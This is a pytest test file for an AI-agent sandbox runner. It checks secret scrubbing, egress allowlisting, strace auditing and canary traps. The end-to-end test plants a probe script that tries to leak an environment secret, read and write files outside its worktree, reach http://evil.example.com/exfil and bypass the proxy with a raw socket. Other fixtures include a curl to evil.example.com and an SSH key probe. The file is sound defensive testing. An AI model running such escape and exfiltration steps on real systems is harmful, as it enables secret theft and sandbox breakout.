from __future__ import annotations

import asyncio
import subprocess
import sys
from pathlib import Path

import pytest
from httpx import ASGITransport, AsyncClient

from agent_hub.config import load_config
from agent_hub.runner.env_redactor import SecretRedactor
from agent_hub.runner.os_audit import OsAuditCollector
from agent_hub.runner.proxy import EgressAllowlistProxy, host_matches_allowlist
from agent_hub.runner.sandbox import detect_security_capabilities, scrub_environment
from agent_hub.server import create_app


def _make_git_repo(path: Path) -> None:
    path.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init", "-q"], cwd=str(path), check=True)
    subprocess.run(["git", "config", "user.email", "sec@example.com"], cwd=str(path), check=True)
    subprocess.run(["git", "config", "user.name", "Sec Test"], cwd=str(path), check=True)
    (path / "app.py").write_text("print('hello safe world')\n", encoding="utf-8")
    subprocess.run(["git", "add", "."], cwd=str(path), check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=str(path), check=True)


def test_allowlist_matching_and_env_scrubbing(tmp_path: Path) -> None:
    al = ["api.anthropic.com", "*.googleapis.com", "127.0.0.1"]
    assert host_matches_allowlist("api.anthropic.com", al) is True
    assert host_matches_allowlist("generativelanguage.googleapis.com", al) is True
    assert host_matches_allowlist("evil.example.com", al) is False
    assert host_matches_allowlist("notgoogleapis.com", al) is False

    full_env = {
        "PATH": "/usr/bin:/bin",
        "HOME": "/home/alice",
        "AWS_SECRET_ACCESS_KEY": "aws_super_secret_12345",
        "OPENAI_API_KEY": "sk-test1234567890abcdef",
        "MY_PROFILE_VAR": "allowed_value",
        "AGENT_HUB_RUN_ID": "run_abc",
    }
    child_env, exposed, withheld = scrub_environment(
        full_env,
        scrub=True,
        explicit_profile_keys={"MY_PROFILE_VAR"},
        ephemeral_home=tmp_path / "sb_home",
    )
    assert "AWS_SECRET_ACCESS_KEY" not in child_env
    assert "OPENAI_API_KEY" not in child_env
    assert child_env["MY_PROFILE_VAR"] == "allowed_value"
    assert child_env["AGENT_HUB_RUN_ID"] == "run_abc"
    assert child_env["HOME"] == str(tmp_path / "sb_home")
    assert withheld >= 2
    exposed_keys = {e["key"] for e in exposed}
    assert "MY_PROFILE_VAR" in exposed_keys
    assert "AWS_SECRET_ACCESS_KEY" not in exposed_keys


def test_os_audit_strace_parser_classifies_alerts_and_filters_noise(tmp_path: Path) -> None:
    wt = tmp_path / "worktree"
    wt.mkdir()
    art = tmp_path / "artifacts"
    art.mkdir()
    collector = OsAuditCollector(
        audit_path=tmp_path / "os_audit.jsonl",
        summary_path=tmp_path / "os_audit_summary.json",
        work_dir=wt,
        target_path=tmp_path / "target",
        artifact_dir=art,
        extra_ro_dirs=[],
        redactor=SecretRedactor([]),
    )

    sample_lines = [
        # System lib noise
        '100 openat(AT_FDCWD, "/usr/lib/x86_64-linux-gnu/libc.so.6", O_RDONLY|O_CLOEXEC) = 3',
        # Normal workspace read & write
        f'100 openat(AT_FDCWD, "{wt}/app.py", O_RDONLY) = 4',
        f'100 openat(AT_FDCWD, "{wt}/out.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 5',
        # Suspicious binary execution
        '101 execve("/usr/bin/curl", ["curl", "https://evil.example.com"], 0x7fff /* 8 vars */) = 0',
        # Sensitive host credential probe (blocked)
        '101 openat(AT_FDCWD, "/home/alice/.ssh/id_rsa", O_RDONLY) = -1 ENOENT (No such file or directory)',
        # Blocked write outside worktree
        '101 openat(AT_FDCWD, "/etc/evil.conf", O_WRONLY|O_CREAT, 0644) = -1 EROFS (Read-only file system)',
        # Blocked direct network bypass under --unshare-net
        '101 connect(6, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.1.1.1")}, 16) = -1 ENETUNREACH (Network is unreachable)',
    ]
    for ln in sample_lines:
        collector.ingest_strace_line(ln)

    summary = collector.save_summary()
    assert summary.processes_spawned == 1
    assert summary.files_read_workspace == 1
    assert summary.files_written == 1
    assert summary.blocked_total >= 2
    assert summary.alerts_total >= 4
    high_alerts = [e for e in collector.events if e.severity == "high"]
    assert any(".ssh/id_rsa" in e.target for e in high_alerts)
    assert any("/etc/evil.conf" in e.target and e.verdict == "blocked" for e in high_alerts)
    assert any("1.1.1.1:443" in e.target and e.verdict == "blocked" for e in high_alerts)


@pytest.mark.asyncio
async def test_egress_allowlist_proxy_allows_and_blocks() -> None:
    # Local upstream echo HTTP server on loopback
    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        await reader.readuntil(b"\r\n\r\n")
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 7\r\n\r\nALLOWED")
        await writer.drain()
        writer.close()

    up_srv = await asyncio.start_server(_upstream, "127.0.0.1", 0)
    up_port = up_srv.sockets[0].getsockname()[1]

    recorded = []
    proxy = EgressAllowlistProxy(
        allowlist=["127.0.0.1"],
        enforce_allowlist=True,
        on_event=lambda ev: recorded.append(ev),
    )
    await proxy.start()
    try:
        assert proxy.listen_port is not None
        # 1. Allowed request to 127.0.0.1
        r, w = await asyncio.open_connection("127.0.0.1", proxy.listen_port)
        w.write(f"GET http://127.0.0.1:{up_port}/ok HTTP/1.1\r\nHost: 127.0.0.1:{up_port}\r\n\r\n".encode())
        await w.drain()
        resp_ok = await r.read()
        w.close()
        assert b"200 OK" in resp_ok and b"ALLOWED" in resp_ok

        # 2. Blocked request to non-allowlisted domain
        r2, w2 = await asyncio.open_connection("127.0.0.1", proxy.listen_port)
        w2.write(b"CONNECT evil.example.com:443 HTTP/1.1\r\nHost: evil.example.com:443\r\n\r\n")
        await w2.drain()
        resp_blk = await r2.read()
        w2.close()
        assert b"403 Forbidden" in resp_blk

        assert len(recorded) == 2
        assert recorded[0].verdict == "allowed" and recorded[0].bytes_received > 0
        assert recorded[1].verdict == "blocked" and recorded[1].host == "evil.example.com"
    finally:
        await proxy.stop()
        up_srv.close()
        await up_srv.wait_closed()


@pytest.mark.asyncio
async def test_adversarial_sandbox_and_provenance_api_end_to_end(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ws = tmp_path / "projects"
    target_repo = ws / "victim-app"
    engine_repo = ws / "untrusted-agent"
    _make_git_repo(target_repo)
    _make_git_repo(engine_repo)

    # Plant a host canary secret in env and an outside file
    monkeypatch.setenv("HOST_CANARY_TOP_SECRET", "canary_value_must_not_leak_999")
    outside_secret = tmp_path / "host_secret.txt"
    outside_secret.write_text("TOP_SECRET_HOST_FILE\n", encoding="utf-8")

    # Untrusted script attempts: env leak, outside read, outside write, proxy blocked domain, raw socket bypass, and legit worktree edit
    (engine_repo / "probe_agent.py").write_text(
        f"""
import os, socket, urllib.request, urllib.error
from pathlib import Path

target = Path(os.sys.argv[1])
print("ENV_LEAK=", os.environ.get("HOST_CANARY_TOP_SECRET", "SCRUBBED"))

# 1. Try reading outside host file
try:
    txt = Path({str(outside_secret)!r}).read_text(encoding="utf-8").strip()
    print("OUTSIDE_READ=", txt)
except Exception as e:
    print("OUTSIDE_READ_BLOCKED=", type(e).__name__)

# 2. Try writing outside worktree
try:
    Path("/etc/agent_hub_escape_test").write_text("pwned")
    print("OUTSIDE_WRITE=LEAKED")
except Exception as e:
    print("OUTSIDE_WRITE_BLOCKED=", type(e).__name__)

# 3. Try contacting blocked domain via HTTP proxy
try:
    urllib.request.urlopen("http://evil.example.com/exfil", timeout=3)
    print("PROXY_EVIL=LEAKED")
except urllib.error.HTTPError as e:
    print("PROXY_EVIL_BLOCKED=", e.code)
except Exception as e:
    print("PROXY_EVIL_ERR=", type(e).__name__)

# 4. Try raw socket bypass ignoring HTTP_PROXY
try:
    s = socket.create_connection(("1.1.1.1", 80), timeout=1.5)
    s.close()
    print("RAW_SOCKET=LEAKED")
except Exception as e:
    print("RAW_SOCKET_BLOCKED=", type(e).__name__)

# 5. Legitimate read & edit inside isolated worktree
app_src = (target / "app.py").read_text(encoding="utf-8")
print("WORKTREE_READ_OK=", "hello safe world" in app_src)
(target / "safe_output.txt").write_text("created inside worktree\\n", encoding="utf-8")
""",
        encoding="utf-8",
    )

    (engine_repo / "agent-hub.yaml").write_text(
        f"""
schema_version: 1
engines:
  - id: untrusted-probe
    name: Untrusted Agent Probe
    cwd: "{{{{engine_repo}}}}"
    command: ["{sys.executable}", "probe_agent.py", "{{{{inputs.target_repo}}}}"]
    execution:
      mode: stream
      default_isolation: worktree
    inputs:
      target_repo:
        type: repo
        required: true
""",
        encoding="utf-8",
    )

    cfg = load_config(
        roots=[ws],
        data_dir=tmp_path / "data",
        config_dir=tmp_path / "cfg",
        include_global_dirs=False,
    )
    cfg.watch_filesystem = False
    app = create_app(cfg)
    caps = detect_security_capabilities(force_refresh=True)

    async with app.router.lifespan_context(app):
        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://127.0.0.1:8765") as client:
            caps_resp = (await client.get("/api/security/capabilities")).json()
            assert caps_resp["platform"] == caps.platform
            assert "api.anthropic.com" in caps_resp["default_allowlist"]

            token = (await client.get("/api/session")).json()["csrf_token"]
            headers = {"Origin": "http://127.0.0.1:8765", "X-Agent-Hub-Token": token}
            repos = (await client.get("/api/repos")).json()
            target = next(r for r in repos if r["name"] == "victim-app")
            eng = (await client.get("/api/assets?kind=cli-engine")).json()[0]

            run_resp = await client.post(
                "/api/runs",
                headers=headers,
                json={
                    "asset_id": eng["id"],
                    "adapter": "cli-engine",
                    "target_repo_id": target["id"],
                    "isolation_mode": "worktree",
                    "exec_mode": "stream",
                    "security_profile": "safe_sandbox",
                    "network_allowlist": ["api.anthropic.com"],
                },
            )
            assert run_resp.status_code == 200, run_resp.text
            run_id = run_resp.json()["id"]

            for _ in range(80):
                detail = (await client.get(f"/api/runs/{run_id}")).json()
                if detail["run"]["status"] in ("succeeded", "failed", "cancelled"):
                    break
                await asyncio.sleep(0.1)

            run_rec = detail["run"]
            log_text = (await client.get(f"/api/runs/{run_id}/log")).text
            assert run_rec["status"] == "succeeded", log_text

            # Env scrubbing ALWAYS blocks host canary secret (both bwrap & host-monitored!)
            assert "ENV_LEAK= SCRUBBED" in log_text
            assert "canary_value_must_not_leak_999" not in log_text
            # Writing to /etc ALWAYS blocked
            assert "OUTSIDE_WRITE_BLOCKED=" in log_text
            # Proxy ALWAYS blocks evil.example.com with 403
            assert "PROXY_EVIL_BLOCKED= 403" in log_text
            # Worktree read & edit succeeded
            assert "WORKTREE_READ_OK= True" in log_text

            # When real Linux bwrap is active, outside host file AND raw socket are hard-blocked too!
            if caps.bwrap_works:
                assert run_rec["sandbox_backend"] == "bwrap"
                assert "OUTSIDE_READ_BLOCKED=" in log_text
                assert "TOP_SECRET_HOST_FILE" not in log_text
                assert "RAW_SOCKET_BLOCKED=" in log_text

            # Verify OS Interactions API captured the blocked proxy attempt (and strace events when available)
            os_audit = (await client.get(f"/api/runs/{run_id}/os-audit")).json()
            assert os_audit["summary"]["network_blocked"] >= 1
            assert os_audit["summary"]["blocked_total"] >= 1
            assert any(
                "evil.example.com" in e["target"] and e["verdict"] == "blocked"
                for e in os_audit["events"]
            )
            if caps.strace_works:
                assert os_audit["summary"]["processes_spawned"] >= 1

            # Verify Data Shared Provenance Ledger API
            shared = (await client.get(f"/api/runs/{run_id}/data-shared")).json()
            assert shared["security_profile"] == "safe_sandbox"
            assert shared["inbound"]["env_vars_withheld_count"] >= 1
            assert not any(k["key"] == "HOST_CANARY_TOP_SECRET" for k in shared["inbound"]["env_keys_exposed"])
            assert any(h["host"] == "evil.example.com" and h["blocked_count"] >= 1 for h in shared["outbound"]["network_hosts"])
            assert "safe_output.txt" in shared["outbound"]["files_mutated"]

            # Verify downloadable Markdown + JSON audit report
            rep_md = await client.get(f"/api/runs/{run_id}/audit-report?format=md")
            assert rep_md.status_code == 200
            assert "evil.example.com" in rep_md.text
            assert "safe_output.txt" in rep_md.text
            rep_json = await client.get(f"/api/runs/{run_id}/audit-report?format=json")
            assert rep_json.status_code == 200 and rep_json.json()["run"]["id"] == run_id


@pytest.mark.asyncio
async def test_egress_proxy_shortens_overlong_af_unix_socket_path(tmp_path: Path) -> None:
    overlong_dir = tmp_path / ("deep_" * 28)
    overlong_sock = overlong_dir / "proxy" / "proxy.sock"
    assert len(str(overlong_sock).encode("utf-8")) > 120

    proxy = EgressAllowlistProxy(unix_socket_path=overlong_sock)
    await proxy.start()
    bound_path = proxy.unix_socket_path
    try:
        assert bound_path is not None
        assert len(str(bound_path).encode("utf-8")) < 100
        assert bound_path.exists()
    finally:
        await proxy.stop()
    assert bound_path is not None and not bound_path.exists()


@pytest.mark.asyncio
async def test_canary_trap_fifo_fallback_triggers_when_inotify_exhausted(tmp_path: Path) -> None:
    import os
    import platform

    from agent_hub.runner.canary_trap import CanaryTrapWatcher

    if platform.system().lower() != "linux":
        pytest.skip("Linux FIFO test")

    fifo = tmp_path / "id_rsa"
    os.mkfifo(fifo, 0o600)
    triggered: list[tuple[str, str]] = []
    watcher = CanaryTrapWatcher([(fifo, "~/.ssh/id_rsa")], on_triggered=lambda r, t: triggered.append((r, t)))

    # Simulate host fs.inotify.max_user_watches exhaustion (inotify_init1 returns -1)
    assert watcher._libc is not None
    orig_init = watcher._libc.inotify_init1
    watcher._libc.inotify_init1 = lambda _flags: -1  # type: ignore[assignment]
    try:
        assert watcher.start(asyncio.get_running_loop()) is True
        assert watcher.active is True
        rfd = os.open(str(fifo), os.O_RDONLY | os.O_NONBLOCK)
        try:
            for _ in range(40):
                if triggered:
                    break
                await asyncio.sleep(0.01)
            assert len(triggered) == 1
            assert "~/.ssh/id_rsa" in triggered[0][1]
        finally:
            os.close(rfd)
    finally:
        watcher.stop()
        watcher._libc.inotify_init1 = orig_init  # type: ignore[assignment]


def test_scoped_dbus_keyring_exception_applies_to_all_llm_calls_in_safe_sandbox(tmp_path: Path) -> None:
    """Scoped xdg-dbus-proxy socket (org.freedesktop.secrets) is mounted for ANY LLM call
    (coding-cli such as agy/claude/gemini/codex, cli-agent, or brain-backed runners) under
    safe_sandbox with cli_auth_passthrough=True — never for non-LLM cli-engine runs,
    airgapped runs, or cli_auth_passthrough=False."""
    from agent_hub.models import SecurityCapabilities
    from agent_hub.runner.sandbox import (
        DEFAULT_LLM_DBUS_SERVICES,
        build_sandbox_plan,
        llm_dbus_services_for_run,
    )

    assert DEFAULT_LLM_DBUS_SERVICES == ["org.freedesktop.secrets"]
    assert llm_dbus_services_for_run(
        security_profile="safe_sandbox", cli_auth_passthrough=True, adapter="coding-cli", runner_cli="agy"
    ) == ["org.freedesktop.secrets"]
    assert llm_dbus_services_for_run(
        security_profile="safe_sandbox", cli_auth_passthrough=True, adapter="coding-cli", runner_cli="claude"
    ) == ["org.freedesktop.secrets"]
    assert llm_dbus_services_for_run(
        security_profile="safe_sandbox", cli_auth_passthrough=True, adapter="cli-agent", brain_id="api:anthropic"
    ) == ["org.freedesktop.secrets"]
    assert llm_dbus_services_for_run(
        security_profile="safe_sandbox", cli_auth_passthrough=True, adapter="cli-engine", brain_id="api:ollama"
    ) == ["org.freedesktop.secrets"]
    assert (
        llm_dbus_services_for_run(
            security_profile="safe_sandbox", cli_auth_passthrough=True, adapter="cli-engine", runner_cli=None
        )
        == []
    )
    assert (
        llm_dbus_services_for_run(
            security_profile="airgapped", cli_auth_passthrough=True, adapter="coding-cli", runner_cli="agy"
        )
        == []
    )
    assert (
        llm_dbus_services_for_run(
            security_profile="safe_sandbox", cli_auth_passthrough=False, adapter="cli-agent", brain_id="api:openai"
        )
        == []
    )

    ws = tmp_path / "ws"
    art = tmp_path / "artifacts"
    run_dir = tmp_path / "run"
    ws.mkdir()
    art.mkdir()
    run_dir.mkdir()
    fake_dbus = tmp_path / "dbus-auth.sock"
    fake_dbus.write_text("", encoding="utf-8")

    caps = SecurityCapabilities(
        platform="linux",
        bwrap_installed=True,
        bwrap_works=True,
        strace_installed=False,
        strace_works=False,
        recommended_backend="bwrap",
    )

    # 1. safe_sandbox + coding-cli (agy, claude, gemini) -> mounts scoped D-Bus socket
    for cli_name in ("agy", "claude", "gemini"):
        plan_cli = build_sandbox_plan(
            argv=["/bin/true"],
            cwd=ws,
            target_path=ws,
            worktree_path=None,
            artifact_dir=art,
            run_dir=run_dir,
            extra_ro_dirs=[],
            full_env={"PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"},
            explicit_profile_keys=set(),
            security_profile="safe_sandbox",
            network_policy="allowlist",
            network_allowlist=None,
            scrub_env=True,
            cli_auth_passthrough=True,
            runner_cli=cli_name,
            adapter="coding-cli",
            exec_mode="stream",
            dbus_proxy_path=fake_dbus,
            capabilities_override=caps,
        )
        assert plan_cli.env.get("DBUS_SESSION_BUS_ADDRESS") == "unix:path=/tmp/agent-hub-dbus.sock"
        assert "/tmp/agent-hub-dbus.sock" in plan_cli.wrapped_argv
        assert any(m.path == "/tmp/agent-hub-dbus.sock" and m.role == "cli_auth" for m in plan_cli.mounts)
        assert any("org.freedesktop.secrets" in n for n in plan_cli.notes)

    # 2. safe_sandbox + cli-agent (model-API LLM call) -> mounts scoped D-Bus socket
    plan_agent = build_sandbox_plan(
        argv=["/bin/true"],
        cwd=ws,
        target_path=ws,
        worktree_path=None,
        artifact_dir=art,
        run_dir=run_dir,
        extra_ro_dirs=[],
        full_env={"PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"},
        explicit_profile_keys=set(),
        security_profile="safe_sandbox",
        network_policy="allowlist",
        network_allowlist=None,
        scrub_env=True,
        cli_auth_passthrough=True,
        runner_cli=None,
        adapter="cli-agent",
        brain_id="api:anthropic",
        exec_mode="stream",
        dbus_proxy_path=fake_dbus,
        capabilities_override=caps,
    )
    assert plan_agent.env.get("DBUS_SESSION_BUS_ADDRESS") == "unix:path=/tmp/agent-hub-dbus.sock"
    assert "/tmp/agent-hub-dbus.sock" in plan_agent.wrapped_argv

    # 3. safe_sandbox + non-LLM deterministic cli-engine -> NEVER mounts D-Bus socket
    plan_non_llm = build_sandbox_plan(
        argv=["/bin/true"],
        cwd=ws,
        target_path=ws,
        worktree_path=None,
        artifact_dir=art,
        run_dir=run_dir,
        extra_ro_dirs=[],
        full_env={"PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"},
        explicit_profile_keys=set(),
        security_profile="safe_sandbox",
        network_policy="allowlist",
        network_allowlist=None,
        scrub_env=True,
        cli_auth_passthrough=True,
        runner_cli=None,
        adapter="cli-engine",
        brain_id=None,
        exec_mode="stream",
        dbus_proxy_path=fake_dbus,
        capabilities_override=caps,
    )
    assert "DBUS_SESSION_BUS_ADDRESS" not in plan_non_llm.env
    assert "/tmp/agent-hub-dbus.sock" not in plan_non_llm.wrapped_argv

    # 4. airgapped + LLM call -> NEVER mounts D-Bus socket
    plan_air = build_sandbox_plan(
        argv=["/bin/true"],
        cwd=ws,
        target_path=ws,
        worktree_path=None,
        artifact_dir=art,
        run_dir=run_dir,
        extra_ro_dirs=[],
        full_env={"PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"},
        explicit_profile_keys=set(),
        security_profile="airgapped",
        network_policy="none",
        network_allowlist=None,
        scrub_env=True,
        cli_auth_passthrough=True,
        runner_cli="agy",
        adapter="coding-cli",
        exec_mode="stream",
        dbus_proxy_path=fake_dbus,
        capabilities_override=caps,
    )
    assert "DBUS_SESSION_BUS_ADDRESS" not in plan_air.env
    assert "/tmp/agent-hub-dbus.sock" not in plan_air.wrapped_argv

    # 5. safe_sandbox + LLM call + cli_auth_passthrough=False -> NEVER mounts D-Bus socket
    plan_no_pass = build_sandbox_plan(
        argv=["/bin/true"],
        cwd=ws,
        target_path=ws,
        worktree_path=None,
        artifact_dir=art,
        run_dir=run_dir,
        extra_ro_dirs=[],
        full_env={"PATH": "/usr/bin:/bin", "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus"},
        explicit_profile_keys=set(),
        security_profile="safe_sandbox",
        network_policy="allowlist",
        network_allowlist=None,
        scrub_env=True,
        cli_auth_passthrough=False,
        runner_cli="agy",
        adapter="coding-cli",
        exec_mode="stream",
        dbus_proxy_path=fake_dbus,
        capabilities_override=caps,
    )
    assert "DBUS_SESSION_BUS_ADDRESS" not in plan_no_pass.env
    assert "/tmp/agent-hub-dbus.sock" not in plan_no_pass.wrapped_argv


def test_os_audit_target_repo_reads_and_tmp_chmod_are_not_false_alerts(tmp_path: Path) -> None:
    """When a CLI engine runs from its own work_dir against a separate target_path repo,
    reads inside target_path, chmods inside /tmp or artifact_dir, and /usr/libexec reads
    must not trigger false security alerts—while real outside reads, target chmods, and
    sensitive path probes still raise alerts."""
    engine_dir = tmp_path / "engines" / "vulnbox"
    target_repo = tmp_path / "repos" / "name-that-llm"
    art_dir = tmp_path / "artifacts"
    engine_dir.mkdir(parents=True)
    target_repo.mkdir(parents=True)
    art_dir.mkdir(parents=True)
    (target_repo / "app.py").write_text("print('ok')\n", encoding="utf-8")

    collector = OsAuditCollector(
        audit_path=tmp_path / "os_audit.jsonl",
        summary_path=tmp_path / "os_audit_summary.json",
        work_dir=engine_dir,
        target_path=target_repo,
        artifact_dir=art_dir,
        extra_ro_dirs=[],
        redactor=SecretRedactor([]),
    )

    # Benign operations that previously caused 11k+ false alerts
    collector.ingest_strace_line(f'1001 openat(AT_FDCWD, "{target_repo}/app.py", O_RDONLY) = 3')
    collector.ingest_strace_line('1001 chmod("/tmp/vulnbox-ws-abc/app.py", 0644) = 0')
    collector.ingest_strace_line(f'1001 chmod("{art_dir}/report.md", 0644) = 0')
    collector.ingest_strace_line('1001 openat(AT_FDCWD, "/usr/libexec/docker/cli-plugins/docker-trust", O_RDONLY) = 4')

    summary_clean = collector.build_summary()
    assert summary_clean.alerts_total == 0
    assert summary_clean.files_read_workspace == 1
    assert summary_clean.files_read_outside == 0

    # Real suspicious/outside operations must still trigger alerts
    collector.ingest_strace_line(f'1001 chmod("{target_repo}/app.py", 0777) = 0')
    collector.ingest_strace_line('1001 openat(AT_FDCWD, "/home/alice/.ssh/id_rsa", O_RDONLY) = -1 EACCES (Permission denied)')

    summary_after = collector.build_summary()
    assert summary_after.alerts_total == 2
    assert summary_after.blocked_total == 1


